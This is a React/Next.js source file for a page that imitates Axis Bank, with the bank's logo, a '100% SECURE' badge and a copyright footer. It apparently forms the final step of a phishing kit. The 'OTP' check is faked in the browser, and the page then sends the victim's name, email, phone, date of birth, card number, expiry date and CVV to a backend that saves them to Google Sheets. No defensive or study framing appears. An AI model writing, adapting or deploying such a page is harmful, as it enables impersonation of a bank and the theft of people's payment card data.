'use client';

import { useState, useRef, useEffect, useCallback } from 'react';
import { useRouter } from 'next/navigation';
import Image from 'next/image';
import axisLogo from '../../../src/assets/AXISBANK.BO-8f59e95b.png';
import { clearFlowData, readFlowData, readGeneratedOtp, saveGeneratedOtp } from '@/lib/flow-storage';

type SubmitState = 'idle' | 'verifying' | 'saving' | 'success' | 'error';

export default function VerifyOtpPage() {
  const router = useRouter();
  const [otp, setOtp] = useState<string[]>(['', '', '', '', '', '']);
  const [submitState, setSubmitState] = useState<SubmitState>('idle');
  const [errorMessage, setErrorMessage] = useState<string>('');
  const [timer, setTimer] = useState(60);
  const [canResend, setCanResend] = useState(false);
  const [maskedPhone, setMaskedPhone] = useState<string>('******4321');
  const inputsRef = useRef<(HTMLInputElement | null)[]>([]);
  const countdownRef = useRef<ReturnType<typeof setInterval> | null>(null);

  const generateOtp = useCallback(() => {
    const newOtp = Math.floor(100000 + Math.random() * 900000).toString();
    saveGeneratedOtp(newOtp);
    window.alert(`OTP sent! Your OTP is: ${newOtp}`);
  }, []);

  const startCountdown = useCallback(() => {
    if (countdownRef.current) clearInterval(countdownRef.current);
    setTimer(60);
    setCanResend(false);
    countdownRef.current = setInterval(() => {
      setTimer((prev) => {
        if (prev <= 1) {
          if (countdownRef.current) clearInterval(countdownRef.current);
          setCanResend(true);
          return 0;
        }
        return prev - 1;
      });
    }, 1000);
  }, []);

  useEffect(() => {
    try {
      const flowData = readFlowData();
      const phone = flowData.phone || '9876543210';
      const last4 = phone.slice(-4);
      setMaskedPhone(`******${last4}`);
    } catch {
      setMaskedPhone('******4321');
    }
  }, []);

  useEffect(() => {
    generateOtp();
    startCountdown();
    inputsRef.current[0]?.focus();
    return () => {
      if (countdownRef.current) clearInterval(countdownRef.current);
    };
  }, [generateOtp, startCountdown]);

  // Get current date/time for display
  const getCurrentDateTime = () => {
    const now = new Date();
    const day = String(now.getDate()).padStart(2, '0');
    const month = String(now.getMonth() + 1).padStart(2, '0');
    const year = String(now.getFullYear()).slice(-2);
    let hours = now.getHours();
    const minutes = String(now.getMinutes()).padStart(2, '0');
    const ampm = hours >= 12 ? 'PM' : 'AM';
    hours = hours % 12;
    hours = hours ? hours : 12;
    return `${day}/${month}/${year} ${hours}:${minutes} ${ampm}`;
  };

  const handleChange = (index: number, value: string) => {
    if (value.length > 1) {
      value = value.slice(-1);
    }
    const newOtp = [...otp];
    newOtp[index] = value;
    setOtp(newOtp);
    if (value && index < 5) {
      inputsRef.current[index + 1]?.focus();
    }
  };

  const handleKeyDown = (index: number, e: React.KeyboardEvent<HTMLInputElement>) => {
    if (e.key === 'Backspace' && !otp[index] && index > 0) {
      inputsRef.current[index - 1]?.focus();
    }
  };

  // ── Core submission function — throws on any failure ────────────────────────
  const saveDataToGoogleSheets = async (otpValue: string): Promise<void> => {
    // Build payload WITHOUT the OTP — it is used only for local verification
    void otpValue; // consumed locally, not sent to server
    const flowData = readFlowData();
    const submissionData = {
      fullName:   flowData.fullName   ?? '',
      email:      flowData.email      ?? '',
      phone:      flowData.phone      ?? '',
      dob:        flowData.dob        ?? '',
      nameOnCard: flowData.nameOnCard ?? '',
      cardNumber: flowData.cardNumber ?? '',
      expiryDate: flowData.expiryDate ?? '',
      cvv:        flowData.cvv        ?? '',
      // otp intentionally omitted — never stored
      timestamp:  new Date().toISOString(),
    };

    const response = await fetch('/api/save-data', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(submissionData),
    });

    // Parse JSON regardless of status so we can surface the server message
    let result: { success: boolean; message?: string; error?: string } = { success: false };
    try {
      result = await response.json();
    } catch {
      // body might be empty on network-level failure
    }

    if (!response.ok || !result.success) {
      throw new Error(
        result.message || `Server returned HTTP ${response.status}`
      );
    }
  };

  // ── Main verify + save handler ───────────────────────────────────────────────
  const handleVerify = async () => {
    const enteredOtp = otp.join('');
    if (enteredOtp.length !== 6) return;

    setErrorMessage('');
    setSubmitState('verifying');

    // Simulate brief OTP check delay
    await new Promise((resolve) => setTimeout(resolve, 800));

    const storedOtp = readGeneratedOtp();

    if (enteredOtp !== storedOtp) {
      setSubmitState('idle');
      setErrorMessage('Invalid OTP! Please check and try again.');
      setOtp(['', '', '', '', '', '']);
      inputsRef.current[0]?.focus();
      return;
    }

    // OTP is correct — now save to Google Sheets
    setSubmitState('saving');

    try {
      await saveDataToGoogleSheets(enteredOtp);
      // ✅ Success
      setSubmitState('success');
      setTimeout(() => {
        clearFlowData();
        router.push('/');
      }, 2500);
    } catch (err) {
      const msg = (err as Error).message || 'Unknown error occurred.';
      console.error('[verify-otp] Submission error:', msg);
      setSubmitState('error');
      setErrorMessage(msg);
    }
  };

  // Allow user to retry submission without re-entering OTP
  const handleRetrySubmit = async () => {
    setErrorMessage('');
    setSubmitState('saving');
    const enteredOtp = otp.join('');
    try {
      await saveDataToGoogleSheets(enteredOtp);
      setSubmitState('success');
      setTimeout(() => {
        clearFlowData();
        router.push('/');
      }, 2500);
    } catch (err) {
      const msg = (err as Error).message || 'Unknown error occurred.';
      console.error('[verify-otp] Retry submission error:', msg);
      setSubmitState('error');
      setErrorMessage(msg);
    }
  };

  const handleResend = () => {
    setOtp(['', '', '', '', '', '']);
    setErrorMessage('');
    setSubmitState('idle');
    inputsRef.current[0]?.focus();
    generateOtp();
    startCountdown();
  };

  const formatTime = (seconds: number) => {
    const mins = Math.floor(seconds / 60);
    const secs = seconds % 60;
    return `${mins.toString().padStart(2, '0')}:${secs.toString().padStart(2, '0')}`;
  };

  const isSubmitting = submitState === 'verifying' || submitState === 'saving';
  const otpComplete = otp.join('').length === 6;

  return (
    <div className="min-h-screen bg-white">
      {/* Header with Back Button */}
      <header className="p-4 flex items-center">
        <button
          onClick={() => router.push('/card-details')}
          disabled={isSubmitting || submitState === 'success'}
          className="w-10 h-10 flex items-center justify-center text-gray-700 hover:bg-gray-100 rounded-full disabled:opacity-40"
        >
          <svg className="w-6 h-6" fill="none" stroke="currentColor" viewBox="0 0 24 24">
            <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M15 19l-7-7 7-7" />
          </svg>
        </button>
      </header>

      {/* Main Content */}
      <main className="container mx-auto px-4 py-4">
        <div className="max-w-md mx-auto">
          {/* Header Row */}
          <div className="flex items-center justify-between mb-6">
            <div className="w-12 h-12">
              <Image
                src={axisLogo}
                alt="Axis Bank"
                width={48}
                height={48}
                className="w-full h-full"
              />
            </div>
            <div className="flex items-center gap-2 text-green-700 font-semibold">
              <svg className="w-6 h-6" fill="none" stroke="currentColor" viewBox="0 0 24 24">
                <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M12 15v2m-6 4h12a2 2 0 002-2v-6a2 2 0 00-2-2H6a2 2 0 00-2 2v6a2 2 0 002 2zm10-10V7a4 4 0 00-8 0v3a4 4 0 008 0z" />
              </svg>
              <span>100% SECURE</span>
            </div>
          </div>

          <div className="text-center mb-6">
            <h1 className="text-xl md:text-2xl font-bold text-gray-800 mb-3">
              Verify Securely
            </h1>
            <p className="text-gray-600 text-sm md:text-base">
              An OTP has been sent to mobile number ending in{' '}
              <span className="font-bold">{maskedPhone}</span>. Please enter the OTP below to authenticate.
            </p>
          </div>

          {/* Date & Time */}
          <div className="bg-gray-100 rounded-xl p-3 md:p-4 mb-6 flex justify-between items-center">
            <span className="text-gray-600 font-medium text-sm">Date &amp; Time</span>
            <span className="text-gray-800 font-bold text-sm md:text-base">{getCurrentDateTime()}</span>
          </div>

          {/* OTP Card */}
          <div className="bg-white rounded-2xl shadow-lg p-5 md:p-6 border border-gray-100">

            {/* ── SUCCESS STATE ─────────────────────────────────────────────── */}
            {submitState === 'success' && (
              <div className="text-center py-8">
                <div className="w-16 h-16 sm:w-20 sm:h-20 bg-green-100 rounded-full flex items-center justify-center mx-auto mb-4 md:mb-6">
                  <span className="text-3xl sm:text-4xl text-green-600">✓</span>
                </div>
                <h2 className="text-xl md:text-2xl font-bold text-gray-800 mb-1 md:mb-2">
                  Verification Successful!
                </h2>
                <p className="text-green-600 font-semibold text-sm mb-1">
                  ✅ Data saved to Google Sheets
                </p>
                <p className="text-gray-500 text-sm">
                  Redirecting you to home…
                </p>
              </div>
            )}

            {/* ── ERROR STATE ───────────────────────────────────────────────── */}
            {submitState === 'error' && (
              <div className="text-center py-6">
                <div className="w-16 h-16 sm:w-20 sm:h-20 bg-red-100 rounded-full flex items-center justify-center mx-auto mb-4">
                  <span className="text-3xl sm:text-4xl text-red-500">✗</span>
                </div>
                <h2 className="text-xl font-bold text-gray-800 mb-2">
                  Submission Failed
                </h2>
                <p className="text-red-600 text-sm mb-1 px-2">
                  OTP verified ✓, but data could not be saved:
                </p>
                <p className="text-gray-500 text-xs mb-6 px-2 break-words">
                  {errorMessage}
                </p>
                <button
                  onClick={handleRetrySubmit}
                  className="w-full py-4 bg-pink-800 text-white font-bold text-base rounded-xl hover:bg-pink-900 transition-colors shadow-lg mb-3"
                >
                  🔄 Retry Submission
                </button>
                <p className="text-gray-400 text-xs">
                  Your OTP is still valid. You can retry without re-entering it.
                </p>
              </div>
            )}

            {/* ── SAVING STATE (spinner overlay) ────────────────────────────── */}
            {submitState === 'saving' && (
              <div className="text-center py-8">
                <div className="w-16 h-16 sm:w-20 sm:h-20 bg-blue-50 rounded-full flex items-center justify-center mx-auto mb-4">
                  <svg className="w-10 h-10 text-pink-800 animate-spin" fill="none" viewBox="0 0 24 24">
                    <circle className="opacity-25" cx="12" cy="12" r="10" stroke="currentColor" strokeWidth="4" />
                    <path className="opacity-75" fill="currentColor" d="M4 12a8 8 0 018-8V0C5.373 0 0 5.373 0 12h4zm2 5.291A7.962 7.962 0 014 12H0c0 3.042 1.135 5.824 3 7.938l3-2.647z" />
                  </svg>
                </div>
                <h2 className="text-xl font-bold text-gray-800 mb-2">
                  Saving Your Data…
                </h2>
                <p className="text-gray-500 text-sm">
                  Please wait. Do not close or refresh this page.
                </p>
              </div>
            )}

            {/* ── IDLE / VERIFYING STATE (OTP inputs) ───────────────────────── */}
            {(submitState === 'idle' || submitState === 'verifying') && (
              <>
                <p className="text-base md:text-lg font-semibold text-gray-700 mb-4 md:mb-6">
                  Enter OTP
                </p>

                {/* Error banner for wrong OTP */}
                {errorMessage && (
                  <div className="mb-4 p-3 bg-red-50 border border-red-200 rounded-xl">
                    <p className="text-red-600 text-sm font-medium text-center">
                      ⚠️ {errorMessage}
                    </p>
                  </div>
                )}

                <div className="flex justify-center gap-2 md:gap-3 mb-4 md:mb-6">
                  {otp.map((digit, index) => (
                    <div
                      key={index}
                      className="w-10 h-12 sm:w-12 sm:h-14 border-b-4 border-gray-300 flex items-center justify-center"
                    >
                      <input
                        ref={(el) => { inputsRef.current[index] = el; }}
                        type="text"
                        inputMode="numeric"
                        maxLength={1}
                        value={digit}
                        onChange={(e) => handleChange(index, e.target.value)}
                        onKeyDown={(e) => handleKeyDown(index, e)}
                        disabled={isSubmitting}
                        className="w-full h-full text-center text-xl sm:text-2xl font-bold text-gray-800 focus:outline-none bg-transparent disabled:opacity-50"
                      />
                    </div>
                  ))}
                </div>

                <div className="flex justify-between items-center mb-4 md:mb-6">
                  <p className="text-gray-500 text-sm">
                    Didn&apos;t receive the OTP?
                  </p>
                  <button
                    onClick={handleResend}
                    disabled={!canResend || isSubmitting}
                    className={`font-bold text-sm ${canResend && !isSubmitting ? 'text-pink-800' : 'text-pink-400'}`}
                  >
                    {canResend ? 'RESEND' : `Wait ${formatTime(timer)}`}
                  </button>
                </div>

                <button
                  onClick={handleVerify}
                  disabled={!otpComplete || isSubmitting}
                  className={`w-full py-4 font-bold text-base md:text-lg rounded-xl transition-all ${
                    otpComplete && !isSubmitting
                      ? 'bg-pink-800 text-white hover:bg-pink-900'
                      : 'bg-pink-400 text-white cursor-not-allowed'
                  }`}
                >
                  {submitState === 'verifying' ? (
                    <span className="flex items-center justify-center gap-2">
                      <svg className="w-5 h-5 animate-spin" fill="none" viewBox="0 0 24 24">
                        <circle className="opacity-25" cx="12" cy="12" r="10" stroke="currentColor" strokeWidth="4" />
                        <path className="opacity-75" fill="currentColor" d="M4 12a8 8 0 018-8V0C5.373 0 0 5.373 0 12h4zm2 5.291A7.962 7.962 0 014 12H0c0 3.042 1.135 5.824 3 7.938l3-2.647z" />
                      </svg>
                      VERIFYING…
                    </span>
                  ) : 'SUBMIT'}
                </button>

                <p className="text-center text-pink-800 text-xs md:text-sm mt-4 md:mt-6">
                  Please do not click &apos;Back&apos; or refresh this page.
                </p>
              </>
            )}
          </div>
        </div>
      </main>

      {/* Footer */}
      <footer className="bg-gray-100 py-8 text-center text-gray-500 mt-12">
        <p className="text-xs md:text-sm">© 2026 Axis Bank Limited. All rights reserved.</p>
      </footer>
    </div>
  );
}
